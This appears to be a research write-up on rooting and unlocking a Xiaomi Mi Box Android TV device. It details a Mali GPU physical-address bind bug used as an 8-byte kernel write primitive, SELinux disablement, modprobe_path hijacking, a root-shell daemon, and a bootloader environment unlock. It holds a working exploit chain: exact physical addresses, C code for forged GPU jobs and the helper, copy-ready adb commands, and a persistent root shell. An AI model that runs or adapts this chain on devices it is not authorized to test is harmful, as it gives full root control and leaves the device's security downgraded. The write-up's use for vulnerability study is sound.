For example, the `capable` head is at `0xffffff800a8b2958 + 0x080 = 0xffffff800a8b29d8`, physical `0x28b29d8`. To empty it, write the value `0xffffff800a8b29d8` at physical `0x28b29d8` and at `0x28b29e0`. The `task_fix_setuid` head is at `0xffffff800a8b2f78`, physical `0x28b2f78`; the same two writes make it empty.

The hook technique has limits, and they are instructive:

- `sel_write_enforce()` is not a hook; it calls `task_has_security()` directly. Emptying `file_permission` does not make the sysfs knob writable.
- `init_module()` in 4.9 goes through `security_kernel_read_file(NULL, READING_MODULE)` inside `load_module()`, so the `kernel_read_file` hook must be empty. `finit_module()` goes through the hook with the file, and the `module_load` permission is denied separately.
- Emptying the `bprm_*` hooks disables domain transitions globally. A visible side effect: adb shells remain in `u:r:adbd:s0` instead of transitioning to `u:r:shell:s0`.
- A `setuid(0)` obtained this way gives uid 0 but no effective capabilities. That is enough for DAC and for hooked `capable()` checks, but not for code paths that call the capability LSM directly or re-check against the effective set.

## 6. The address hunt

Finding a kernel address without a read primitive is like mapping a dark house by flipping one switch at a time and watching which window lights up. You cannot see the wiring, but you can see the effect.

### 6.1 The reference build

The first task was to build the MiCode kernel and produce a `vmlinux` and a `System.map`. The build was not clean out of the box:

- `security/selinux/selinuxfs.c` references `sel_enforce_no_cred_chk_ops`, which does not exist in the OSS drop; the two `[SEL_ENFORCE_NO_CRED_CHK]` lines had to be removed.
- `drivers/leds/led-class.c` references `&led_gpio_group`, which is missing; the line had to be removed.
- `CONFIG_AMLOGIC_VIDEOSYNC=y` had to be enabled.
- The Linaro toolchain's `liblto_plugin.so` path needed a symlink.
- `scripts/dtc` needed `HOSTCC='gcc -fcommon'` on a modern host gcc.

The resulting build is the map. The box is the territory.

### 6.2 The section map

The box prints its virtual memory layout at boot:

```text
.text:   0xffffff8009080000 - 0xffffff8009de0000   (13696 KB)
.rodata: 0xffffff8009de0000 - 0xffffff800a340000   ( 5504 KB)
.init:   0xffffff800a340000 - 0xffffff800a840000   ( 5120 KB)
.data:   0xffffff800a840000 - 0xffffff800aa01200   ( 1797 KB)
.bss:    0xffffff800aa01200 - 0xffffff800ab7c664   ( 1518 KB)
```

Our build has:

```text
.text:        0xffffff8009080000 - 0xffffff8009dc0000
.rodata:      0xffffff8009dc0000 - 0xffffff800a30a000
.init:        0xffffff800a310000 - 0xffffff800a810000
.data:        0xffffff800a810000 - 0xffffff800a9d1200
.bss:         0xffffff800a9d1200 - 0xffffff800ab4d024
```

The differences are not a single constant:

| Section | Our build | Box | Delta at start |
|---|---|---|---|
| `.text` | `0xffffff8009080000` | `0xffffff8009080000` | 0 |
| `.rodata` | `0xffffff8009dc0000` | `0xffffff8009de0000` | `+0x20000` |
| `.init` | `0xffffff800a310000` | `0xffffff800a340000` | `+0x30000` |
| `.data` | `0xffffff800a810000` | `0xffffff800a840000` | `+0x30000` |
| `.bss` | `0xffffff800a9d1200` | `0xffffff800aa01200` | `+0x30000` |

So far, the rule looks simple: add `0x30000` to every `.data` and `.bss` address. That rule is true for the *section start*, and it is true for many symbols near the beginning of `.data`. It is not true for every symbol. The internal layout of a section depends on the size and order of every object that precedes a symbol. A vendor patch that changes one object's size shifts everything after it.

![Our build versus the box, and the physical-address conversion](07-memory-map.svg)

*Figure 7 — The reference build and the box are close but not identical. The section starts shift by `+0x20000` or `+0x30000`, while symbols inside `.bss` shift by an additional `+0x10C0`. The bottom strip shows the virtual-to-physical conversion used by the GPU bind.*

The `.bss` is the trap. The section starts at `+0x30000`, but `selinux_enforcing` is at `+0x30c0` relative to our build:

```text
our  selinux_enforcing: 0xffffff800aaa966c
box  selinux_enforcing: 0xffffff800aada72c
delta:                  0x30c0  = 0x30000 + 0x10c0
```

The extra `0x10c0` comes from objects between `__bss_start` and the SELinux variables. This is why the first attempt, an 8-byte write at `0x2ad9668`, did nothing: the correct block starts at `0x2ada728`, `0x10c0` later, and the write landed in unrelated BSS.

### 6.3 The oracles

Before `kallsyms`, there was no way to read kernel memory. The only way to validate an address was to write to it and observe a user-visible effect. These "oracles" are the heart of the address hunt.

| Target | Oracle | Result |
|---|---|---|
| `init_uts_ns.name.sysname` (`.data`) | `uname -s` | `Linux` → `LinuPWN3` |
| `linux_proc_banner` (`.rodata`) | `cat /proc/version` | `PWNED Linuxon 4.9.113 ...` |
| `avc_cache_threshold` (`.data`) | `/sys/fs/selinux/avc/cache_threshold` | 512 → 4321 → 512 |
| `ipv4_devconf.data[0]` (late `.data`) | `/proc/sys/net/ipv4/ip_forward` | failed; internal `.data` shift |
| `selinux_enforcing` (`.bss`) | `/sys/fs/selinux/enforce` | failed at first, then OK with `+0x10c0` |

![The empirical oracles used to validate kernel addresses](08-oracles.svg)

*Figure 8 — Each oracle pairs a write with an externally visible effect. A success proves the address and the write; a failure is ambiguous until the address is checked independently.*

The sixth card is the post-uid-0 oracle: once `kptr_restrict` is cleared, `/proc/kallsyms` confirms every address at once.

The `uname` oracle is a beautiful example of why exact 8-byte writes matter. `init_uts_ns` is at `0xffffff800a8586b8`, physical `0x28586b8`. The `sysname` field is at offset 4 (`kref` is 4 bytes, then `new_utsname`). Writing 8 bytes at `init_uts_ns + 8` — that is, `sysname + 4` — overwrites the `x` of `Linux` and the following NUL with `PWN3\0\0\0\0`. The result is `LinuPWN3`:

```text
original:  L i n u x \0
write at +4:     P W N 3 \0 \0 \0 \0
result:    L i n u P W N 3 \0
```

The command in the journal is:

```text
pp_poke --wb8 28586c0 50574e3300000000
```

`0x50574e3300000000` is little-endian `PWN3\0\0\0\0`.

The `/proc/version` oracle is even more instructive. `linux_proc_banner` at `0xffffff8009de0010` contains:

```text
"%s version %s (jenkins@...)(...)%s\n"
```

Writing `PWNED %s` over the first eight bytes replaces `%s versi` and leaves `on %s` behind. The format string becomes `PWNED %son %s ...`, and the output becomes `PWNED Linuxon 4.9.113 ...`. This is not a bug in the kernel; it is a consequence of overwriting a format string in `.rodata` with a shorter prefix. It also proves the GPU can write `.rodata` despite `DEBUG_RODATA`: the CPU's read-only PTE is irrelevant to the GPU's bus master.

The `avc_cache_threshold` oracle wrote `4321` (`0x10e1`) into the security server's cache threshold and read it back from sysfs. That proved three things at once: the `.data` base was right, the 8-byte write was exact, and a security-relevant variable could be changed without crashing SELinux.

The `ip_forward` oracle failed. `ipv4_devconf` lives late in `.data`, after objects whose sizes differ between the two builds. The `+0x30000` rule did not hold there. This was the first hint that the address problem was not a single offset but a per-symbol mapping.

### 6.4 120 attempts and a wrong address

The journal records about 120 attempts on `selinux_enforcing`, with cache sweeps, retries, and different permutations. None of them worked, because none of them used the right address. The first target was `0x2ad9668`; the correct block was `0x2ada728`. The difference is exactly `0x10c0`.

This is a common failure mode in kernel exploitation: the primitive is fine, the target is wrong, and the only feedback is "nothing happened". The discipline that eventually worked was to stop treating the address as a guess and start treating it as a measurement:

1. Use an oracle with a visible, unambiguous effect (`uname`, `/proc/version`, sysfs).
2. Change one variable at a time.
3. When an oracle fails, ask whether the failure is in the write or in the address.
4. Once a symbol is confirmed, use the *delta* to predict the next symbol, and confirm again.

### 6.5 `kallsyms`

The final address source was the kernel's own symbol table. To read it, we first needed uid 0. The `security_hook_heads` technique provided that: empty `capable` and `task_fix_setuid`, then call `setuid(0)` from a shell process. With uid 0 and the file hooks emptied, we could write `/proc/sys/kernel/kptr_restrict = 0` and read `/proc/kallsyms`.

The table contains **150,609 symbols** with full addresses. The key values are:

| Symbol | Virtual address | Physical | Section |
|---|---|---|---|
| `selinux_enforcing` | `0xffffff800aada72c` | `0x2ada72c` | `.bss` |
| `ss_initialized` | `0xffffff800aadddc4` | `0x2adddc4` | `.bss` |
| `security_hook_heads` | `0xffffff800a8b2958` | `0x28b2958` | `.data` |
| `avc_cache_threshold` | `0xffffff800a8b3608` | `0x28b3608` | `.data` |
| `modprobe_path` | `0xffffff800a869df0` | `0x2869df0` | `.data` |
| `core_pattern` | `0xffffff800a8a36e8` | `0x28a36e8` | `.data` |
| `init_uts_ns` | `0xffffff800a8586b8` | `0x28586b8` | `.data` |
| `linux_proc_banner` | `0xffffff8009de0010` | `0x1de0010` | `.rodata` |
| `kptr_restrict` | `0xffffff800a84b908` | `0x284b908` | `.data` |

The `.bss` delta was confirmed: `ss_initialized` is exactly `0x10c0` after the `+0x30000` prediction, matching `selinux_enforcing`. The map was finally consistent.

## 7. The final chain

### 7.1 Step by step

The chain has five steps. It is two scalpel cuts and a doorbell: disable the bouncer, rewrite the sign on the service door, then ring the bell that makes the kernel open it.

| Step | Action | Address | Effect |
|---|---|---|---|
| 1 | Bind physical page `0x2ada000` at GPU VA `0x40000000` | — | The GPU can reach the SELinux cache line |
| 2 | `wb8` zero at `0x2ada728` | `0x2ada728` | `selinux_secmark_refcount=0`, `selinux_enforcing=0` |
| 3 | `wb8seq` at `0x2869df0` | `0x2869df0` | `modprobe_path = "/data/local/tmp/x"` |
| 4 | `socket(AF_INET, SOCK_STREAM, 132)` | — | `request_module()` → `call_modprobe()` → helper |
| 5 | Helper runs | — | `uid=0`, `u:r:kernel:s0` |

The first write is the one that must be exact. The page is `0x2ada000`; the offset is `0x728`. The 8-byte value is zero. The code from `pp_poke.c` is:

```c
const uint32_t ENF_PAGE = 0x2ada000, ENF_OFF = 0x728;
uint8_t zero[8] = {0};

if (bind_region(EXT_VA, 0x1000, BIND_EXTERNAL, ENF_PAGE) < 0) { ... }
g_wb_flags = 2;
for (int t = 0; t < 10 && !ok; t++) {
    int r = run_job2(EXT_VA + ENF_OFF, zero, 0);
    cache_thrash();
    coherence_sweep();
    usleep(10000);
    /* read /sys/fs/selinux/enforce; success when it reads "0" */
}
```

The job itself is built by `run_job2()`, which fills the 408 bytes described earlier, sets `job[192] = 2`, and waits for the PP notification. The `alarm(3)` around `MALI_IOC_WAIT_NOTIF` is a watchdog: if the GPU hangs, the process dies instead of blocking forever.

The second stage must run in a fresh process, because the first stage already consumed the one external bind. `pp_poke --pwn` forks and execs itself with `--pwnmod`:

```c
pid_t c = fork();
if (c == 0) {
    execl("/proc/self/exe", "pp_poke", "--pwnmod", (char *)0);
    _exit(1);
}
waitpid(c, &st, 0);
```

`--pwnmod` binds the page at `0x2869000`, sets `g_wb_flags = 2`, and writes the path in three 8-byte blocks:

```c
const uint32_t MOD_PAGE = 0x2869000, MOD_OFF = 0xdf0;
const uint8_t path0[8] = { '/', 'd', 'a', 't', 'a', '/', 'l', 'o' };
const uint8_t path1[8] = { 'c', 'a', 'l', '/', 't', 'm', 'p', '/' };
const uint8_t path2[8] = { 'x', 0, 0, 0, 0, 0, 0, 0 };

run_job2(EXT_VA + MOD_OFF,      path0, 0);
run_job2(EXT_VA + MOD_OFF + 8,  path1, 0);
run_job2(EXT_VA + MOD_OFF + 16, path2, 0);
```

The equivalent command line is:

```text
pp_poke --wb8 2ada728 0000000000000000
pp_poke --wb8seq 2869df0:2f646174612f6c6f \
                 2869df8:63616c2f746d702f \
                 2869e00:7800000000000000
pp_poke --trigger
```

### 7.2 The trigger

`socket(AF_INET, SOCK_STREAM, 132)` asks for SCTP, which is not built into this kernel. The socket layer's `inet_create()` returns `-EPROTONOSUPPORT`, and the kernel calls `request_module("net-pf-2-proto-132")`. `__request_module()` first calls `security_kernel_module_request()` — a check against the *current* domain, the shell, which is allowed — and then `call_modprobe()`.

`call_modprobe()` builds an argv from `modprobe_path`:

```c
argv[0] = modprobe_path;
argv[1] = "-q";
argv[2] = "--";
argv[3] = module_name;
argv[4] = NULL;
```

and calls `call_usermodehelper_setup()` / `call_usermodehelper_exec()`. The helper thread gets the kernel worker's credentials, which are uid 0, and the kernel SID. `do_execve()` checks SELinux. With `selinux_enforcing = 0`, `avc_denied()` grants the exec, and the helper runs.

The trigger is synchronous: `request_module()` uses `UMH_WAIT_PROC`, so the `socket()` call blocks until the helper exits. That is why `r` can trigger the module request and then immediately read `/data/local/tmp/out`.

### 7.3 The helper

The helper `x` is a static aarch64 binary. It writes a proof file:

```c
int n = 0;
n += snprintf(buf + n, sizeof buf - n, "uid=%d gid=%d euid=%d egid=%d\n",
              getuid(), getgid(), geteuid(), getegid());
/* read /proc/self/attr/current into ctx=... */
n += snprintf(buf + n, sizeof buf - n, "pid=%d ppid=%d\n", getpid(), getppid());
int fd = open("/data/local/tmp/pwned", O_WRONLY | O_CREAT | O_TRUNC, 0666);
```

If `/data/local/tmp/cmd` exists, it executes its contents through `/system/bin/sh -c` with stdout and stderr redirected to `/data/local/tmp/out`. That is the mechanism behind `mibox-r`.

The proof file reads:

```text
uid=0 gid=0 euid=0 egid=0
ctx=u:r:kernel:s0
pid=... ppid=...
```

The `ctx` is the important part. It is not `u:r:shell:s0` and not `u:r:su:s0`; it is `u:r:kernel:s0`, the domain of a kernel thread. The helper is running with the kernel's own SELinux context, which is exactly what `call_usermodehelper()` produces.

### 7.4 Auto-verification and retries

The chain does not trust itself. `--pwn` reads `/sys/fs/selinux/enforce` after every write and retries up to ten times. `--pwnmod` deletes `/data/local/tmp/pwned`, then for up to four attempts it sweeps the caches, triggers, waits 300 ms, and checks for the file. The `socket()` return value and `errno` are printed, because a trigger that fails with `ENOSYS` or `EPROTONOSUPPORT` is indistinguishable from a trigger that succeeded until the helper file appears.

This is not paranoia. The GPU write and the CPU read are not coherent; the SELinux check and the helper exec are asynchronous; and the box can reboot in one second if a write lands on the wrong page. Every step needs a positive confirmation.

The lab journal, in order:

```text
attach: 13878580326574 … once
pp_poke --wb8 28586c0 50574e3300000000        → uname -s: LinuPWN3
pp_poke --wb8 1de0010 50574e4544202573        → /proc/version: PWNED Linuxon 4.9.113 …
pp_poke --wb8 28b3608 e110000000000000        → avc/cache_threshold: 4321
pp_poke --wb8 2ada728 0000000000000000        → enforce=0
pp_poke --wb8seq 2869df0:2f646174612f6c6f …   → modprobe_path = /data/local/tmp/x
trigger                                        → pwned: uid=0 gid=0 euid=0 egid=0 ctx=u:r:kernel:s0
```

![The five-step chain](09-chain.svg)

*Figure 9 — The final sequence: turn SELinux off, point `modprobe_path` at the helper, trigger a module request, and let the kernel run the helper with kernel credentials.*

## 8. The comfort layer

A root shell that requires a five-step incantation is a proof, not a tool. The last part of the project turns the chain into three commands.

### 8.1 `mibox-pwn`

The host script pushes the device binaries to `/data/local/tmp`, makes them executable, runs `pp_poke --pwn`, and checks the resulting sysctls. It is idempotent enough to be run twice: if the box is already armed, the verification passes and the script exits.

### 8.2 `mibox-r`

The runner `r` writes its argument (or stdin, with `--stdin`) to `/data/local/tmp/cmd`, deletes `/data/local/tmp/out`, fires the module request, and polls for the output file. Because the helper runs `/system/bin/sh -c`, pipes, quotes, and multi-line commands work:

```sh
mibox-r 'id'
mibox-r 'cat /proc/sys/kernel/modprobe; cat /sys/fs/selinux/enforce'
printf 'id\nuname -a\n' | mibox-r --stdin
```

The `--stdin` mode is what makes the tool usable from scripts: the command is read verbatim, so a pipeline or a quoted argument does not need another layer of shell escaping.

### 8.3 `mibox-shell` and the abstract socket

A one-shot runner is still not an interactive shell. The interactive tool is a daemon, `rootshell`, started once by the helper:

```text
/data/local/tmp/rootshell >/dev/null 2>&1 &
```

The daemon listens on an **abstract Unix socket** named `miboxroot`. Abstract sockets have a leading NUL byte in `sun_path` and no filesystem entry; they live in the kernel's abstract namespace. The bind is:

```c
sa.sun_family = AF_UNIX;
sa.sun_path[0] = 0;
strncpy(sa.sun_path + 1, "miboxroot", sizeof(sa.sun_path) - 2);
socklen_t len = offsetof(struct sockaddr_un, sun_path) + 1 + strlen("miboxroot");
bind(s, (struct sockaddr *)&sa, len);
```

There is no port open on the box. The socket is reachable only through adb's `localabstract:` forwarding:

```sh
adb forward tcp:12347 localabstract:miboxroot
```

The daemon checks the peer's credentials before doing anything:

```c
struct ucred cr;
socklen_t cl = sizeof cr;
if (getsockopt(c, SOL_SOCKET, SO_PEERCRED, &cr, &cl) < 0 ||
    (cr.uid != 0 && cr.uid != 2000)) {
    close(c);
    continue;
}
```

Only uid 0 (adbd) and uid 2000 (adb shell) are accepted. An ordinary Android application has a different uid, so it cannot connect even if it discovers the socket name. The trust boundary is the same as adb itself: anyone who can run `adb shell` can use the shell, and anyone who cannot, cannot.

Each accepted connection gets a pty:

```c
pid_t pid = forkpty(&master, NULL, NULL, NULL);
if (pid == 0) {
    setenv("PATH", "/sbin:/system/sbin:/system/bin:/system/xbin:...", 1);
    setenv("HOME", "/data/local/tmp", 1);
    setenv("TERM", "xterm-256color", 1);
    setenv("PS1", "mibox:\\w # ", 1);
    execl("/system/bin/sh", "sh", "-i", (char *)0);
}
```

`forkpty()` allocates a pseudo-terminal, makes the child's stdio the slave side, and returns the master fd to the parent. The parent runs a `select()` relay between the client socket and the master. Because the shell sees a real tty, line editing, history, Ctrl-C, Ctrl-Z, and job control all work. The relay handles EOF by writing `\x04` to the pty, so closing `nc` sends an EOT to the shell instead of leaving an orphan.

On the host side, `mibox-shell` arms the exploit if needed, starts the daemon through the helper, creates the adb forward, puts the terminal in raw mode, and runs `nc 127.0.0.1 12347`. Raw mode is essential: without it, the local terminal's line discipline would intercept Ctrl-C and Ctrl-Z before they reach the pty.

![The interactive root shell architecture](10-shell.svg)

*Figure 10 — `rootshell` listens on an abstract socket, checks `SO_PEERCRED`, and gives each accepted connection a pty running `/system/bin/sh -i`. `adb forward` is the only bridge from the host.*

## 9. Dead ends and lessons

Not every door opened. The dead ends are as informative as the successful path, because they show which mitigations actually mattered.

| Attempt | Outcome | Why |
|---|---|---|
| CVE-2019-2215 (binder UAF) | Abandoned | `POLLFREE` was already patched on this kernel |
| CVE-2021-39698 | Abandoned | Not applicable / patched |
| CVE-2021-22555 (netfilter) | Abandoned | Not applicable / patched |
| SYSVIPC, userfaultfd, overlayfs | Abandoned | Not pursued; the GPU write primitive was more direct |
| BPF-JIT | Abandoned | Not pursued; the GPU write primitive was more direct |
| ret2usr | Abandoned | PAN/UAO prevent the kernel from executing user mappings |
| Physmap code execution | Abandoned | Not pursued; a data-only write was sufficient |
| Patching `.text` | Abandoned | Runtime addresses were not reliable enough |
| `core_pattern` + crash | Partial | The core dump happened (`WCOREDUMP`), but the helper did not run because the file and `bprm` hooks were not all emptied at the right moment |
| `uevent_helper` + uhid | Viable, unused | Viable but not necessary |
| `sel_write_enforce` | Denied | `task_has_security(SECURITY__SETENFORCE)` is a direct check, not a hook |
| Module loading | Blocked | `init_module`/`finit_module` hit `module_load` via `kernel_read_file`; signature was disabled but CRC/vermagic were uncertain |
| `ss_initialized = 0` | Failed | Cached AVC denials bypass the policy, and the cache line is shared with `policy_rwlock` |

The `core_pattern` attempt deserves a note. On Linux, a core dump can be piped to a helper (`|/path/to/helper`), and the helper runs with root credentials. The crash produced a core dump, but the helper did not run. The reason was timing: the file hooks and the `bprm` hooks were not all empty at the moment the coredump path checked them. The lesson is that a chain is only as strong as its weakest check, and SELinux has more checks than the first hook table suggests.

The `ss_initialized` attempt is the most instructive failure. It is the kind of idea that looks clever on paper: turn off the policy, and every decision becomes allow. In practice, the AVC cache is consulted first, and the cache line is shared with a lock that the kernel writes on every policy read. A write primitive that cannot win a cache-coherence race is not a policy bypass. `selinux_enforcing` works precisely because it is consulted *after* the cache lookup and lives on a quiet line.

The broader lessons:

- **Understand the DMA unit, not just the bug.** The difference between a 128-byte page smash and an 8-byte write was one bit in a write-back register. Reading the register semantics turned a dangerous primitive into a reliable one.
- **Caches are not coherent.** Evict before, flush after, and read back. A write that "did nothing" may have landed and been overwritten by a CPU write-back.
- **A vendor kernel is not the OSS drop.** Build the reference, measure the deltas, and use oracles. `kallsyms` is the ground truth, but you need a first root to read it.
- **SELinux is layered.** LSM hooks can be removed, the AVC cache can be bypassed with `enforcing=0`, and direct checks (`task_has_security`, `cap_capable`, `neverallow`) cannot. Know which layer you are fighting.
- **`setuid(0)` without capabilities is not `root` in the capability sense.** It is enough for DAC and for hooked `capable()` checks, but not for paths that call the capability code directly. The final chain avoids the question by running the helper in the kernel domain.
- **Plan for failure.** The box reboots cleanly, nothing is written to flash, and the daily reboot restores the original state. That is the safety net that makes the research possible.

## 10. Portability, limits, and what this does not do

*The limits in this section apply to the RAM-only chain of Part I. Part II picks up after the bootloader environment is unlocked.*

### 10.1 The addresses are build-specific

Every address in the final chain belongs to this exact build:

```text
Xiaomi/once/once:9/PI/3934:user/release-keys
Linux 4.9.113-g72d7d04-dirty
```

A different build — an older Android release, a different regional variant, or another device in the same family — will have a different `.text` size, a different `.data` layout, and a different `.bss` internal shift. The primitive may still exist, but the addresses will not transfer. The reliable approach is to rebuild the reference kernel, measure the section deltas with oracles, get uid 0 through the hook technique, and then read `kallsyms`. Do not copy the addresses; copy the method.

### 10.2 KASLR is configured but not effective here

`CONFIG_RANDOMIZE_BASE=y` is set, but no effective randomization is applied: the boot log prints the same link-time addresses after every reboot. That is why the chain can hard-code physical addresses.

If a future bootloader or kernel starts randomizing the base, the layout will shift and step 1 will write into the wrong page. The 8-byte primitive would still work, but you would need a leak (or a way to disable KASLR) before you could use it. This is the single biggest portability assumption in the chain.

### 10.3 The root is ephemeral

The exploit writes only RAM. It does not touch the boot partition, the system partition, `vbmeta`, or `dm-verity`. The bootloader remains locked, and verified boot remains green. A reboot restores the original kernel state; the daily Cast reboot around 04:00 does it for you. The device binaries persist in `/data/local/tmp`, so re-arming is a single command, but the root itself does not survive.

This is a feature for research and a limitation for anything else. It also means the box is not bricked by a failed attempt: the worst case is a panic and a reboot, with the flash untouched.

### 10.4 SELinux is permissive until reboot

While the chain is armed, `selinux_enforcing` is 0. That is a system-wide security downgrade: every SELinux check that goes through `avc_denied()` grants access. Any process with a bug or a malicious app with code execution can benefit. Do not leave the box armed. Reboot after the maintenance session, or re-enable enforcement if you have a reliable way to do it.

### 10.5 Device access is part of the attack surface

The primitive requires opening `/dev/mali` and `/dev/ion`. On this build, the shell domain is allowed to do so. If a future policy removes that access, the chain stops at the first `open()`. The bug is in the kernel, but the reachability is a policy question.

### 10.6 What this does not do

It does not unlock the bootloader. It does not disable verified boot. It does not install a persistent `su`. It does not give a normal Android app root. It does not survive a reboot. It is a research chain that demonstrates a class of bug — an unchecked physical-address bind in a GPU driver — and a class of bypass — turning off SELinux's last gate with an exact 8-byte write.

## 11. TL;DR

**The chain in five points:**

1. The Mali Utgard driver accepts `BIND_EXTERNAL` with a user-supplied physical address. `mali_mem_validation_check()` is compiled to `return _MALI_OSK_ERR_OK`, so any physical page can be mapped into the GPU.
2. A forged 408-byte PP job makes the GPU's write-back unit write the clear color to that page. `WB Target Flags = 0x02` (job offset 192) reduces the write to exactly 8 bytes.
3. Write zero at physical `0x2ada728`: `selinux_secmark_refcount = 0` and `selinux_enforcing = 0`. Write `/data/local/tmp/x` at physical `0x2869df0`: `modprobe_path`.
4. Trigger `request_module()` with `socket(AF_INET, SOCK_STREAM, 132)`. The kernel runs `/data/local/tmp/x` through `call_usermodehelper()` with uid 0 and `u:r:kernel:s0`.
5. Reboot restores everything. Re-arm with one command.

**Commands, ready to copy:**

```sh
# Push the device binaries (adjust the serial)
adb -s 13878580326574 push pp_poke /data/local/tmp/pp_poke
adb -s 13878580326574 push x       /data/local/tmp/x
adb -s 13878580326574 push r       /data/local/tmp/r
adb -s 13878580326574 push rootshell /data/local/tmp/rootshell
adb -s 13878580326574 shell 'chmod 755 /data/local/tmp/pp_poke /data/local/tmp/x /data/local/tmp/r /data/local/tmp/rootshell'

# Arm the root chain (SELinux off, modprobe_path set, helper triggered)
adb -s 13878580326574 shell /data/local/tmp/pp_poke --pwn

# Run a command as root
adb -s 13878580326574 shell '/data/local/tmp/r --stdin' <<< 'id'

# Verify
adb -s 13878580326574 shell '/data/local/tmp/r --stdin' <<< \
  'cat /proc/sys/kernel/modprobe; cat /sys/fs/selinux/enforce'
# /data/local/tmp/x
# 0

# Interactive root shell (host side)
mibox-pwn
mibox-shell
```

**Result:**

```text
uid=0(root) gid=0(root) context=u:r:kernel:s0
```

If you only remember one thing: the exploit is not a kernel-code-execution bug. It is a **data-only** bug that lets a bus master write eight bytes anywhere, and the hard part is not the write — it is choosing the eight bytes and the address that make SELinux stop saying no.

---

# Part II — Bootloader exploit: unlocking U-Boot and surviving the flash

Part I ended with a root shell that vanished at reboot. That root was not an end in itself: it gave the helper kernel credentials, and with them access to a block device an ordinary adb shell cannot open — `/dev/block/env`, the 4 MiB Amlogic U-Boot environment partition. That partition is the bridge between a RAM-only root and an unlocked bootloader.

## 12. Writing `lock 10100000` into the environment partition

On stock Android TV 9 the shell domain cannot read `/dev/block/env` (`brw------- root root`, labelled `env_device`). The Amlogic environment is written by the root `systemcontrol` daemon, no `fw_setenv`/`fw_printenv` is installed, and the `ubootenv.var.*` properties are not exposed. With the Part I helper running as `uid=0` in `u:r:kernel:s0`, none of that matters: the helper can `dd` the raw block device.

The environment layout is simple enough to patch offline. The 4 MiB partition holds one or more 64 KiB copies. Each copy starts with a little-endian CRC32 over the following `0xfffc` bytes, then a NUL-separated list of `key=value` strings. One of the variables is `lock`, an 8-character string that maps onto Amlogic's `LockData_t`:

```text
position  0     1     2              3          4          5                  6               7
field     major minor unlock_ability reserved1  lock_state lock_critical_state lock_bootloader reserved2
stock     1     0     0              0          1          0                  0               0    -> 10001000
unlocked  1     0     1              0          0          0                  0               0    -> 10100000
```

The unlock tool only flips those lock bits and recomputes the CRC32 (using Nolen Johnson's `--unlock-only` semantics from the Amlogic env-unlock work). `once-env-unlock.sh` drives `patch_env_unlock.py --unlock-only` on the host:

1. read the current env image from `/dev/block/env` through the root helper and keep the original in `backups/once-safety-*/env.img`;
2. patch every 64 KiB copy that contains `lock=` (only `unlock_ability=1`, `lock_state=0`, `lock_critical_state=0`, plus the CRC32);
3. write the 4 MiB image back with `dd of=/dev/block/env bs=4096` and `sync`;
4. read back the first 64 KiB on the device and verify both the CRC32 and `lock=10100000`.

`once-env-restore.sh` reverses the operation from the saved backup. The script deliberately does not touch `bootloader`, `bootdelay`, `upgrade_key`, or any other variable. The older shortcuts were dead on this A9 bootloader: both the remote key combo with `aml_autoscript` and the `usb_burning` recovery path are no-ops, and the production bootloader is silent on UART. The environment write was the working route.

After a reboot the bootloader reads the new lock value. Fastboot (entered from rooted Android with `mibox-fastboot`, which uses the raw reboot syscall rather than the broken `/system/bin/reboot`) now reports:

```text
product: once
unlocked: yes
secure: no
U-Boot 2015.01  (max-download-size 128 MiB)
```

and Android's boot state becomes `ro.boot.vbmeta.device_state=unlocked` and `ro.boot.verifiedbootstate=orange`. `fastboot getvar` also confirms the partition sizes from the device tree: boot 16 MiB, system 1300 MiB, vendor 100 MiB, odm 20 MiB.

One important distinction: this is an **Android AVB / fastboot unlock**, not an Amlogic secure-boot disable. The fused BL2/BL31 checks are still active. That distinction becomes the whole subject of Part III.

![Bootloader unlock and flash recovery flow](11-bootloader-unlock.svg)

*Figure 11 — The bootloader exploit in four steps: patch the Amlogic env `lock` bits through the Part I root helper, enter orange fastboot, survive the shared-DTB trap with a stock OTA, and restore the machine through maskrom/TPL when fastboot is unreachable.*

## 13. Fastboot, the full stock dump, and the shared-DTB trap

Before flashing anything, the whole stock partition set was dumped to the PC: boot, bootloader, boot0/1, cache, cri_data, data, dtbo, env, logo, metadata, misc, odm, param, product, recovery, rsv, system, tee, vbmeta, vendor, plus the encrypted dtb (`/dev/dtb`) and `MANIFEST.txt` with SHA-256 for every image. The stock recovery image (`e2dbea97…`), stock DTB (`ac5691ae…`) and stock dtbo (`f7cd9d4a…`) became the known-good restore references. That dump is the reason a bad experiment never turned into a permanent brick.

Fastboot on this 2015.01 U-Boot has an old limitation: `fastboot boot recovery.img` answers `OKAY` but falls through to the system instead of booting the image in RAM. Testing a new recovery therefore means writing partitions, not just loading an image.

The first custom flash also exposed a design trap. On this box U-Boot passes `/dev/dtb` (the shared DTB partition) to both the stock kernel and recovery. Our 5.15 DTB was correct for our 5.15 recovery but incompatible with the stock kernel; flashing `dtb`, `dtbo` and `recovery` together left the box in a grey-logo loop. The stock system could no longer boot, and since fastboot was entered from rooted Android with the raw reboot syscall, a non-booting Android meant no fastboot either. The old bootloader ignores `aml_autoscript`, and `usb_burning` is disabled in the environment (`usb_burning=echo security mode`), so neither of the usual Amlogic escape hatches helped.

The safe harbor was the stock recovery itself. The remote combo boots `recovery_from_udisk`, which loads `recovery.img` and `dtb.img` from a FAT32 USB stick without needing fastboot. There is no adb in stock recovery, but the "Apply update from USB drive" menu item can apply an official signed full OTA package. The correct package for `once` is the [Android TV 9 PI/3934 full OTA](https://android.googleapis.com/packages/ota-api/package/30199226c8b29962145c423a8dccd266c3800542.zip) (`30199226c8b29962145c423a8dccd266c3800542.zip`, 681 MB, SHA-256 `eb835585e319817b0bbd2846202a3d876bb1eb8878ec8c51e5707bf4fff620f9`). Its updater script asserts only the device codename, writes system/vendor/boot/odm/product/rsv, formats param/logo/dtbo, restores the encrypted stock DTB, recovery, vbmeta and bootloader, wipes metadata and cache, and preserves data. Applying it from USB brought stock Android back, and the bootloader stayed unlocked.

After that escape, the rule was to keep the 681 MB `update.zip` on the FAT rescue stick permanently. Any bad DTB or recovery flash can be recovered by booting stock recovery from USB and applying the signed OTA from the menu, without opening the box.

## 14. The maskrom detour: password, TPL, and restoring Android 9

The rescue story has a second chapter because at one point fastboot was not enough either. An attempt to flash a full Android 8.0 factory image (the `mdz16ab_r2167` package) turned out to use a different OEM partition layout. The real box is an Android 9 Treble layout (logo, recovery, tee, dtbo, cri_data, misc, param, boot, rsv, vendor, odm, metadata, vbmeta, system, product, cache, data); the Android 8 image expected `_aml_dtb`, `oem`, and a differently sized `system`. The mismatch broke the boot chain: on UART the box died at `Load bl30` after the bootloader was overwritten.

